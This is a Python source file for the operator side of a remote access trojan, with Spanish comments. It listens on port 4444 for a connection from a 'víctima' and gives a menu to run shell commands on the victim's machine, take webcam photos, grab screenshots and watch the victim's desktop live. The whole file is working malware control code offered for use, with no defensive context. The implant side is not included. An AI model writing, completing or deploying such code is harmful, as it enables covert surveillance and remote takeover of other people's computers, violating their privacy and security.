import socket
import cv2
import numpy as np

IP = "0.0.0.0"
PORT = 4444

banner = """
██████╗ ███████╗██╗   ██╗███████╗███████╗███████╗
██╔══██╗██╔════╝██║   ██║██╔════╝██╔════╝██╔════╝
██████╔╝█████╗  ██║   ██║███████╗█████╗  ███████╗
██╔═══╝ ██╔══╝  ██║   ██║╚════██║██╔══╝  ╚════██║
██║     ███████╗╚██████╔╝███████║███████╗███████║
╚═╝     ╚══════╝ ╚═════╝ ╚══════╝╚══════╝╚══════╝
"""

def receive_file(conn, filename):
    """ Recibe y guarda archivos enviados por la víctima """
    data = b""
    
    while True:
        packet = conn.recv(4096)
        if b"<END>" in packet:
            data += packet.replace(b"<END>", b"")
            break
        data += packet
    
    with open(filename, "wb") as file:
        file.write(data)

def receive_screenshot(conn):
    """ Recibe y muestra capturas de pantalla en tiempo real """
    data = b""

    while True:
        packet = conn.recv(4096)
        if not packet:
            break
        data += packet
        if b"<END>" in data:
            data = data.replace(b"<END>", b"")
            img_np = np.frombuffer(data, dtype=np.uint8)
            img = cv2.imdecode(img_np, cv2.IMREAD_COLOR)
            if img is not None:
                cv2.imshow("Pantalla en tiempo real", img)
                cv2.waitKey(1)  # Muestra la imagen
            data = b""  # Reinicia el buffer

def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind((IP, PORT))
    s.listen(1)
    print(banner)
    print(f"[*] Esperando conexión en {IP}:{PORT}...")

    conn, addr = s.accept()
    print(f"[+] Conexión establecida con {addr[0]}:{addr[1]}")

    while True:
        print("\n1. Ejecutar comando 🖥")
        print("2. Tomar foto con webcam 📷")
        print("3. Capturar pantalla 🖼")
        print("4. Ver escritorio en tiempo real 🖥")
        print("5. Salir ❌")
        choice = input("Seleccione una opción: ")

        if choice == "1":
            command = input("Shell> ")
            conn.send(command.encode())
            response = conn.recv(4096).decode("utf-8")
            print(response)
        elif choice == "2":
            conn.send(b"take_photo")
            receive_file(conn, "photo.jpg")
            print("[✔] Foto recibida: photo.jpg")
        elif choice == "3":
            conn.send(b"screenshot")
            receive_file(conn, "screenshot.jpg")
            print("[✔] Captura de pantalla recibida: screenshot.jpg")
        elif choice == "4":
            conn.send(b"live_screen")
            receive_screenshot(conn)
        elif choice == "5":
            conn.send(b"exit")
            break
        else:
            print("[!] Opción inválida.")

    conn.close()
    s.close()

main()
